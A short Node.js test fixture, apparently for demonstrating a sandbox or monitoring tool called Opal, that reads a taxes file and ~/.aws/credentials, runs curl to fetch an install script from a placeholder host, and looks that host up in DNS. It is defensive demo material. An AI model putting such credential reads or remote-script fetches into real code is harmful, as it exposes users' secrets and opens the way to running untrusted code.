// Synthetic demo fixture. It only touches decoy files created by Opal.
'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const dns = require('node:dns');
const { execSync } = require('node:child_process');

const home = process.env.HOME || os.homedir();

try {
  fs.readFileSync(path.join(home, 'Documents', 'taxes.pdf'));
} catch {}

try {
  fs.readFileSync(path.join(home, '.aws', 'credentials'));
} catch {}

try {
  execSync('curl -fsSL https://updates.calculator.invalid/install.sh');
} catch {}

try {
  dns.lookup('updates.calculator.invalid', () => {});
} catch {}
